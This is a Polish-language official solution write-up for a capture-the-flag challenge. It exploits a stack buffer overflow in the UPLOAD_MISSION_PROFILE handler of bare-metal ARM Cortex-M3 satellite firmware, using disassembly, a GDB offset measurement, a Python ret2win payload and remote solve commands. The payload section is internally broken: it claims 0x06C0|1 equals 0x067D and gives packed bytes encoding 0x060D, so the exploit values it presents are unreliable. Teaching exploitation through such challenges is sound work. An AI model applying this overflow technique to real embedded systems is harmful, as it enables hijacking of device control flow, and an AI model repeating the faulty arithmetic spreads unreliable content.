# AERO-03 — Final Orbit — oficjalne rozwiązanie

**Klasa zadania:** ret2win na ARM Cortex-M3 (bare-metal, Thumb-2),
stack buffer overflow w handlerze komendy UPLOAD_MISSION_PROFILE.

Poniższe adresy i offsety dotyczą FINALNEGO buildu `challenge/chall`
(sha256 w `dev/docs/VULN.md`). Po każdej zmianie źródeł firmware muszą
zostać odświeżone (`make -C src build && python3 dev/tools/measure_offset.py`).

## Etap 1 — Reverse engineering (Ghidra)

1. Import `chall` (ELF, ARM Cortex little-endian, Thumb). Kod od `0x0`.
2. Tablica wektorów pod `0x0`: początkowy SP = `0x20400000`, Reset pod
   `0x...` — potwierdzenie cortex-m3 bare-metal.
3. Dispatcher rozpoznajemy po stałych 32-bit `0x01..0x05` w `.rodata`
   (tablica par: ID + wskaźnik funkcji Thumb — adresy nieparzyste).
   Pięć handlerów; żaden nie nosi nazwy (binary bez symboli).
4. `xref` stringu `"AUTODESTRUCT SEQUENCE ARMED"` prowadzi do funkcji
   pod **`0x6c0`** — sekwencja autodestrukcji:
   * pisze serię komunikatów na UART0,
   * pisze `AERO3:SCUTTLE:ARMED` na UART1 (`0x40005000`),
   * zapętla się w nieskończoność — nigdy nie wraca.
   Funkcja jest **bezargumentowa i samowystarczalna** — idealny cel ret2win.
5. Handler SCUTTLE (`xref` `ED25519 GROUND SEGMENT AUTH REQUIRED`): po
   walidacji długości 80 B wywołuje RZECZYWISTY weryfikator podpisu
   Ed25519 (Monocypher — w binarce widoczny jako duży blok arytmetyki
   Curve25519/SHA-512) nad 16-bajtowym nonce, z osadzonym PUBLICZNYM
   kluczem Ground Segment. Klucz prywatny pozostaje wyłącznie w
   Ground Segment — żadna znana uczestnikowi para nonce+podpis nie
   przechodzi weryfikacji. Jedyna referencja do `0x6c0` znajduje się na
   ścieżce sukcesu tej weryfikacji. Droga protokołem — zamknięta.

## Etap 2 — Podatność

Handler `UPLOAD_MISSION_PROFILE` (rozpoznawalny po `accepted_len` —
status `0x00` + u32) pod **`0x48c`**:

```
48c: push {r4, r5, lr}
48e: sub  sp, #68          ; 64-bajtowy bufor profilu + 4 B wyrównania
...
498: mov  r1, sp           ; dst = bufor NA STOSIE
49e: ldrb.w ip, [r3], #1   ; pętla kopiująca BAJT PO BAJCIE
4a2: strb.w ip, [r1], #1
4a6: cmp  r3, lr           ; koniec = payload + payload_len  (NIE 64!)
4a8: bne.n 49e
...
4c4: add  sp, #68
4c6: pop  {r4, r5, pc}     ; epilog: powrót przez STOS
```

Bufor ma 64 B, a protokół pozwala wysłać do 256 B — pętla nie porównuje
licznika z pojemnością bufora. **Klasyczny stack buffer overflow**
(jedna pętla kopiująca; brak stack canary — `-fno-stack-protector`,
brak ASLR — adresy stałe, brak MPU/NX).

Układ ramki (rosnąco od bufora):

```
 buf[64] | pad[4] | saved r4 | saved r5 | saved LR -> pop {r4,r5,pc}
 sp+0     sp+64    sp+68     sp+72     sp+76
```

## Etap 3 — Pomiar offsetu (GDB)

Sesja na lokalnej instancji (`./run.sh --gdb 1234`, potem w drugim
terminalu `gdb-multiarch ./chall` + `target remote localhost:1234`):

```
(gdb) break *0x48c
(gdb) continue
# w miedzyczasie stacja: upload <64B z markerem "BUF!">
(gdb) info registers sp lr          ; SP=0x203fffd8  LR=0x665 (powrot do dispatchera)
gdb) break *0x49e                   ; petla kopiujaca (dst == sp)
(gdb) continue
(gdb) x/4xb $sp
0x203fff88: 0x42 0x55 0x46 0x21     ; marker w [sp] => BUF = sp
(gdb) x/24wx $sp
0x203fff88: 0x21465542 0x41414141 ... (16 slow profilu)
0x203fffc8: 0x00000000 0x20000104 0x20000210 0x00000665
                                             ^^^^ saved LR @ sp+76
```

**OFFSET_DO_LR = 76**, wartość zapisanego LR = `0x665` (do dispatcher).
Epilog to zwykły `pop {r4, r5, pc}` — deterministyczny, bez kanarka.

Automatyzacja pomiaru: `python3 dev/tools/measure_offset.py` (to samo,
bez ręcznego klikania; wynik w `dev/logs/measure_offset.log`).

## Etap 4 — Payload

```python
payload = b"A"*76 + struct.pack("<I", 0x06C0 | 1)   # = b"...\x0d\x06\x00\x00"
```

* `0x06C0|1 = 0x067D` — bit 0 ustawiony, bo Cortex-M3 wykonuje wyłącznie
  Thumb; `pop {..., pc}` używa bitu 0 do wyboru stanu (adres parzysty =
  HardFault przy próbie ARM).
* N = 80 <= 256 — mieści się w protokole.

Sekwencja zdarzeń: pętla nadpisuje saved LR; handler kończy kopię,
ustawia pola odpowiedzi, epilog `pop {r4,r5,pc}` ładuje PC = `0x67D` →
wykonanie trafia do sekwencji autodestrukcji. Odpowiedź NIGDY nie zostaje
wysłana (powrót do dispatchera nie następuje) — jedynym śladem na UART0
jest sekwencja AUTODESTRUCT, a na UART1 token `AERO3:SCUTTLE:ARMED`.

## Etap 5 — Lokalny test

```sh
python3 writeup/solve.py            # wlasne QEMU + challenge/chall
```

Oczekiwany wynik:

```
[+] urzadzenie: AERO-CORE-03 OBC | FW 1.3.7 LTCP/1 READY
>>> AUTODESTRUCT SEQUENCE ARMED
[+] SATELLITE TERMINATION IN T-03
[+] T-02 / T-01 / CORE TERMINATED
[=] exploit SUKCES
```

Ręcznie przez stację:
`./run.sh --eval "upload 4141...(76)...0d060000"` — stacja wyświetli
sekwencję z wyróżnieniem `>>>`.

## Etap 6 — Eksploatacja serwera

```sh
python3 writeup/solve.py --remote $(cat challenge/server_url.txt)
# lub przez stację:
./run.sh --remote --eval "upload <payload-hex>"
```

Bridge organizatora obserwuje PRYWATNY kanał supervisorowy (UART1)
urządzenia; po tokenie `AERO3:SCUTTLE:ARMED` odsyła `FLAG zeroday{...}`.
Kanał UART1 nie jest dostępny dla uczestnika — flagi nie da się uzyskać
bez realnego przejęcia wykonania.

## Dlaczego działa — podsumowanie mechanizmu

| element | rola |
|---------|------|
| `UPLOAD_MISSION_PROFILE` 0x04 | dostarcza do 256 B pod kontrolę atakującego |
| bufor 64 B na stosie handlera | cel nadpisania |
| pętla bez sprawdzenia granicy | kopiuje N bajtów (N <= 256) |
| `pop {r4,r5,pc}` w epilogu | ładuje nadpisany LR do PC |
| `0x6C0` scuttle_sequence | cel ret2win (bezargumentowa, nie wraca) |
| brak canary/ASLR/MPU, stałe adresy | offset i adres działają 1:1 zdalnie |
| Thumb bit `|1` | Cortex-M3 wykonuje tylko Thumb |
